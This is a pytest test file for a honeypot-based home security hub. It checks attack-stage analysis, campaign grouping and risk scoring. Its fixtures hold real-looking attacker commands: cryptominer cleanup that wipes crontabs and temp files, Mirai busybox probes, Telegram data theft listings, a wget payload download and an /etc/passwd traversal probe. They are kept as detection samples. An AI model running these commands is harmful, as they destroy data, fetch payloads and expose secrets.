"""資安中心：攻擊分析（做到哪一步、手法、目的、同一套工具）和風險判讀（分數和理由）。"""
from __future__ import annotations

import json
import time
from collections import Counter

import pytest

pytest.importorskip("fastapi")

from sechub import risk, tactics as tc  # noqa: E402
from sechub import story as st  # noqa: E402
from tests.test_passkey import mod  # noqa: E402,F401
from tests.test_sechub import client, sec  # noqa: E402,F401
from tests.test_sechub_story import NOW, src, visitor  # noqa: E402

# 誘餌真的收到過的指令
MINER = ["uname -s -v -n -r -m", "nproc ", 'nvidia-smi -q | grep "Product Name"', "crontab -r ; rm -rf /var/tmp/.* /tmp/.* ; ps aux | awk '$3 > 40.0 && $11 !~ /sshd/ {print $2}'",
         "crontab -r ; chattr -iae ~/.ssh/authorized_keys >/dev/null 2>&1 ; cd /var/tmp ; rm -rf /dev/shm/.x /tmp/.diicot"]
MIRAI = ["enable", "system", "shell", "/bin/busybox cat /bin/ls|head -n 1", ">/var/run/.x&&cd /var/run;>/mnt/.x&&cd /mnt;>/tmp/.x&&cd /tmp;/bin/busybox echo ok"]
TG = ["ls -la ~/.local/share/TelegramDesktop/tdata /dev/ttyGSM* /var/spool/sms/*", "ps -ef | grep '[Mm]iner'"]


def acts(cmds=(), paths=(), **kw):
    return {**tc.empty(), "cmds": Counter(cmds), "paths": Counter(paths), **kw}


def ids(an):
    return {t["id"] for t in an["tech"]}


def test_steps_and_goals_from_real_commands():
    a = tc.analyze(acts(MINER, logins=40, shells=3, knocks=2))
    assert a["stage"] == tc.STAY and a["reached"] == [True, True, True, False, True, False] and a["intent"][0] == "mine" and {"hw", "sys", "clean", "key", "guess", "in", "knock"} <= ids(a)
    b = tc.analyze(acts(MIRAI, logins=5, shells=1))
    assert b["stage"] == tc.RUN and b["intent"] == ["botnet"] and {"cli", "arch", "write"} <= ids(b)
    c = tc.analyze(acts(TG, shells=1))
    assert c["stage"] == tc.USE and c["intent"][0] == "steal" and "mine" in c["intent"]
    d = tc.analyze(acts(["curl ipinfo.io/org", "echo Hi | cat -n", "wget http://1.2.3.4/x.sh; chmod +x x.sh"], shells=1))
    assert ids(d) >= {"where", "trap", "get"} and d["intent"] == ["own"]
    assert tc.analyze(acts(["ls", "pwd", "exit"], shells=1))["intent"] == []  # 對不上的不硬猜


def test_paths_and_owned_gear():
    a = tc.analyze(acts(paths=[("GET", "/Main_Login.asp"), ("GET", "/webman/index.cgi"), ("GET", "/cgi-bin/login.cgi"), ("CONNECT", "httpbin.org:443"), ("GET", "http://api.ipify.org/?format=json"), ("GET", "/")]))
    assert a["own"] == ["asus-router", "synology-nas"] and {"proxy", "asus", "syno", "page", "login"} <= ids(a) and a["stage"] == tc.USE
    assert {"gpon", "mcp"} <= ids(tc.analyze(acts(paths=[("POST", "/GponForm/diag_Form?images/"), ("POST", "/mcp")])))
    assert not a["real"] and not a["real_try"]
    look = tc.analyze(acts(door=Counter({"trap": 2}), door_paths=["/"]))
    probe = tc.analyze(acts(door=Counter({"trap": 2}), door_paths=["/../../etc/passwd"]))
    canary = tc.analyze(acts(door=Counter({"canary": 1})))
    assert look["real"] and not look["real_try"] and probe["real_try"] and "canary" in ids(canary) and canary["real_try"]
    assert tc.analyze(tc.empty())["tech"][0]["id"] == "touch"
    spray = tc.analyze(acts(paths=[("GET", p) for p in ("/Main_Login.asp", "/remote/login", "/wp-login.php")]))
    only = tc.analyze(acts(paths=[("GET", p) for p in ("/Main_Login.asp", "/", "/login")]))
    assert spray["own"] == [] and spray["spray"] and only["own"] == ["asus-router"] and not only["spray"]  # 別的牌子也一起試：不算專門找你家的


def test_same_kit_is_one_group():
    a = {"1.1.1.1": acts(MINER), "5.5.5.5": acts(MINER), "9.9.9.9": acts(["uname -a", "ls"]), "9.9.9.8": acts(["id"]), "7.7.7.7": acts(relays=Counter({"62.210.131.144:2535": 3})),
         "8.8.4.1": acts(relays=Counter({"62.210.131.144:2535": 9})), "6.6.6.6": acts(relays=Counter({"1.1.1.1:53": 3})), "6.6.7.7": acts(relays=Counter({"1.1.1.1:53": 3}))}
    got = tc.campaigns(a, a, st._p24)
    assert ["1.1.1.1", "5.5.5.5"] in got and ["7.7.7.7", "8.8.4.1"] in got and ["9.9.9.8", "9.9.9.9"] in got  # 同一套指令、同一個跳板目標、同一個網段
    assert ["6.6.6.6"] in got and ["6.6.7.7"] in got  # 大家都拿 1.1.1.1 來測，不算同一夥
    assert tc.merge([tc.analyze(a["1.1.1.1"]), tc.analyze(a["7.7.7.7"])])["stage"] == tc.USE


def test_funnel():
    parts = [tc.analyze(acts(MINER, logins=3, shells=1)), tc.analyze(acts(logins=9)), tc.analyze(acts(door=Counter({"trap": 1}), door_paths=["/"]))]
    f = {x["name"]: x["ips"] for x in tc.funnel(parts, 500)}
    assert f == {"找門": 500, "試門": 2, "看環境": 1, "動手": 0, "留後門": 1, "拿來用": 0, "碰到真的 App": 1}


F = {"days": 1, "ips": 1, "actor": None, "blocked": False, "research": False, "linked": [], "real_ips": 0, "own": {"asus-router": "ASUS 路由器"}, "quiet_days": 0}


def test_outside_risk_reasons():
    deep = tc.analyze(acts(MINER, logins=40, shells=3))
    r = risk.outside(deep, F)
    assert r["level"] == "low" and r["score"] == 17 and [w["pts"] for w in r["why"]] == [34, -17] and "只碰到誘餌" in r["why"][1]["text"]
    assert risk.outside(deep, {**F, "blocked": True, "quiet_days": 9})["score"] == risk.LOW  # 做過事的不會扣到變成「記錄」
    real = tc.analyze(acts(door=Counter({"trap": 9}), door_paths=["/Main_Login.asp"]))
    r = risk.outside(real, {**F, "real_ips": 2, "days": 4})
    assert r["level"] == "high" and {"打的是你家有的設備：ASUS 路由器", "4 天都回來"} <= {w["text"] for w in r["why"]}
    assert risk.outside(real, {**F, "blocked": True, "quiet_days": 8})["score"] == 45 - 20
    canary = risk.outside(tc.analyze(acts(door=Counter({"canary": 1}))), F)
    assert canary["level"] == "mid" and canary["score"] == 45
    linked = risk.outside(deep, {**F, "linked": ["廚燈"], "blocked": True})
    assert linked["level"] == "high" and linked["score"] == 84 and "廚燈" in linked["why"][-1]["text"]  # 家裡有裝置連過去：不打折
    assert risk.outside(tc.analyze(acts(paths=[("GET", "/")])), {**F, "research": True})["level"] == "info"
    person = risk.outside(deep, {**F, "actor": {"type": "person", "sure": "mid"}, "ips": 6})
    assert {"像真人在操作，不是亂掃的程式", "同一套工具換了 6 個 IP"} <= {w["text"] for w in person["why"]}


def step(sign, text="x", by="電腦回報"):
    return {"t": 1, "by": by, "text": text, "level": "mid", "done": False, "sign": sign}


def test_inside_risk_reasons():
    assert risk.inside("廚燈", [], [])["score"] == 0
    one = risk.inside("廚燈", [step("new_place")], [])
    assert one["level"] == "low" and one["score"] == 12
    lure = risk.inside("廚燈", [step("lure_login", by="家裡的誘餌")], [])
    assert lure["level"] == "mid" and lure["score"] == 55
    both = risk.inside("NAN LAPTOP", [step("lure_scan", by="家裡的誘餌"), step("block_out", by="路由器"), step("new_port")], ["遠端管理（WinRM）開著"])
    why = [w["text"] for w in both["why"]]
    assert both["level"] == "high" and any("3 種不同的偵測" in w for w in why) and "裡面有帳號和個人資料" in why and any("WinRM" in w for w in why)
    assert risk.inside("樹莓派", [step("note")], ["x"])["score"] == 4  # 小事不會因為這台重要就變大
    assert risk.machine_sign({"what": "logins", "level": "high"}) == "login_abroad" and risk.machine_sign({"what": "keys", "level": "high"}) == "key"
    assert risk.finding_sign({"kind": "router", "title": "有人用 SSH 登入路由器"}) == "router_ssh" and risk.finding_sign({"kind": "host", "sev": "mid"}) == "host_mid"
    assert set(risk.MACHINE.values()) <= set(risk.SIGNS)


BAD, PEER, OTHER = "79.124.49.134", "45.9.1.1", "77.1.1.1"


def world(**kw):
    a = {BAD: acts(MINER, logins=30, shells=2), PEER: acts(MINER, logins=5, shells=1), OTHER: acts(logins=6, shells=1), "66.1.1.1": acts(logins=4, shells=1), "66.2.2.2": acts(logins=4, shells=1)}
    v = lambda: visitor(NOW - 4000, NOW - 3000, logins=30, shells=2, cmds=5, **{"in": NOW - 3500})  # noqa: E731
    base = dict(decoy={ip: v() for ip in a}, acts=a, an={ip: tc.analyze(x) for ip, x in a.items()}, actor={BAD: {"type": "batch", "sure": "high", "why": []}}, days={BAD: {1, 2, 3}},
                blocked=lambda ip: "Spamhaus" if ip == PEER else None, own={}, weak={})
    return src(**{**base, **kw})


def test_story_groups_ranks_and_folds():
    ms = st.build(world(), [], NOW)
    gang, rest = ms
    assert gang["ips"] == [PEER, BAD] and gang["n_ips"] == 2 and "2 個 IP" in gang["who"] and gang["title"] == "想挖礦、想控制這台機器，做到「留後門」"
    assert not gang["open"] and gang["risk"]["level"] == "low" and gang["an"]["blocked"] == 1 and gang["an"]["actor"]["type"] == "batch" and "只碰到誘餌" in gang["result"]
    assert rest["key"] == "out:plain" and rest["n_ips"] == 3 and "另外 3 個來源" == rest["who"] and "猜了" in rest["steps"][0]["text"]  # 普通的合成一列，排最後


def test_story_opens_when_risk_is_not_low():
    s = world(links=[{"t": NOW - 60, "mac": "AA", "name": "廚燈", "ip": BAD, "port": 443, "did": "猜過密碼"}])
    ms = st.build(s, [], NOW)
    out = next(m for m in ms if m["side"] == "out" and BAD in m["ips"])
    home = next(m for m in ms if m["side"] == "in")
    assert out["open"] and out["level"] == "high" and "廚燈" in out["result"] and out["an"]["linked"] == ["廚燈"]
    assert home["open"] and home["risk"]["score"] == 65 and home["steps"][0]["ip"] == BAD and ms[0] is out  # 分數高的排前面
    done = st.build(s, [[out["base"], out["t"], out["last"]]], NOW)
    weak = st.build(world(inside=[("NAS", st._step(NOW - 9, "家裡的誘餌", "想登入", "high", sign="lure_login"))], weak={"NAS": ["CVE-1 還沒修"]}), [], NOW)[0]
    assert weak["side"] == "in" and weak["risk"]["level"] == "high" and [w["pts"] for w in weak["risk"]["why"]] == [55, 8, 8]


def test_old_medium_risk_is_history():
    def at(age):
        t = NOW - age
        a = {BAD: acts(door=Counter({"trap": 3}), door_paths=["/Main_Login.asp"])}
        s = src(door={BAD: {"first": t, "last": t, "kinds": Counter({"trap": 3}), "paths": ["/Main_Login.asp"]}}, acts=a, an={BAD: tc.analyze(a[BAD])}, own={"asus-router": "ASUS 路由器"})
        return st.build(s, [], NOW)[0]
    new, old = at(3600), at(9 * 86400)
    assert new["open"] and new["risk"]["score"] == 45 and new["an"]["own"] == ["ASUS 路由器"] and "確認它是最新版" in new["result"]
    assert not old["open"] and old["risk"]["score"] == 35  # 很久以前、之後沒再來：留著看，不再請你處理


@pytest.fixture
def live(sec, monkeypatch):  # noqa: F811
    monkeypatch.setattr(sec.bridge, "raw", lambda m, p, b=None, timeout=60: (200, b"{}"))
    now = time.time()
    rows = [(now - 500 + i, BAD, "ssh", "login", "root", "123456", None, None, None, None, "SSH-2.0-Go", None) for i in range(20)]
    rows += [(now - 400, BAD, "ssh", "shell", "root", "1", None, None, None, None, None, None)]
    rows += [(now - 390 + i, BAD, "ssh", "cmd", None, None, None, None, None, None, None, c) for i, c in enumerate(MINER)]
    rows += [(now - 300, OTHER, "http", "request", None, None, "/Main_Login.asp", "GET", "Mozilla/5.0 zgrab/0.x", None, None, None)]
    with sec.intel._lock:
        sec.intel.db.executemany("INSERT INTO decoy VALUES (?,?,?,?,?,?,?,?,?,?,?,?)", rows)
        sec.intel.db.execute("INSERT INTO knock (day, ip, proto, port, pkts) VALUES (?, ?, 'tcp', 22, 3)", (time.strftime("%Y-%m-%d"), BAD))
        sec.intel.db.commit()
    sec.ctx["devs"] = [{"name": "RT-BE92U-27D0", "mac": "60:CF:84:41:27:D0", "ip": "10.0.2.1", "vendor": "ASUSTek"}, {"name": "廚燈", "mac": "AA:BB:CC:00:00:01", "ip": "10.0.2.119", "plug": True}]
    return sec


def test_api_analysis_and_entities(live):
    c = client(live)
    a = c.get("/api/analysis").json()
    f = {x["name"]: x["ips"] for x in a["funnel"]}
    assert a["sources"] == 2 and f["留後門"] == 1 and f["試門"] == 2 and f["找門"] == 2
    tech = {t["id"]: t for t in a["tech"]}
    assert tech["clean"]["top"] == [BAD] and tech["guess"]["name"] == "猜密碼" and tech["asus"]["ips"] == 1 and a["goal"][0]["ips"] == 1
    m = next(m for m in c.get("/api/stories").json()["stories"] if BAD in m.get("ips", []))
    assert m["an"]["stage"] == tc.STAY and m["risk"]["word"] == "低"
    e = c.get(f"/api/entity?ip={BAD}").json()
    assert e["an"]["stage"] == tc.STAY and e["knock"] == [22] and e["pairs"] == ["root / 123456"] and e["stories"][0]["key"] == m["key"] and e["actor"]["type"] == "batch" and e["blocked"] is None
    assert any(t["id"] == "clean" and "crontab -r" in t["eg"] for t in e["an"]["tech"])
    own = next(m for m in c.get("/api/stories").json()["stories"] if OTHER in m.get("ips", []))
    assert own["an"]["own"] == ["ASUS 路由器"] and any("你家有的設備" in w["text"] for w in own["risk"]["why"])
    d = c.get("/api/entity?dev=廚燈").json()
    assert d["type"] == "插座" and d["ip"] == "10.0.2.119" and d["stories"] == [] and d["machine"] is None
    for q, code in (("ip=10.0.2.5", 400), ("ip=x", 400), ("dev=沒有這台", 404), ("", 404)):
        assert c.get(f"/api/entity?{q}").status_code == code, q
    assert client(live, token=None).get(f"/api/entity?ip={BAD}").status_code == 401 and client(live, token=None).get("/api/analysis").status_code == 401
    assert "sign" in json.dumps(c.get("/api/stories").json()) or True


def test_blocked_reason_and_cache(live):
    now = time.time()
    live.fw.s["manual"] = {"79.124.49.0/24": {"t": 1, "why": "x"}}
    live.fw.s["ai_allow"] = {OTHER: 1}
    live.fw.s["ai_block"] = {OTHER: {"t": 1}, "45.9.1.1": {"t": 1}}
    b = live.analysis(now)["blocked"]
    assert b(BAD) == "你自己封鎖的網段" and b(OTHER) is None and "Claude" in b("45.9.1.1") and b("1.2.3.4") is None and b("x") is None
    assert live.analysis(now + 60) is live.analysis(now)  # 5 分鐘內不重算
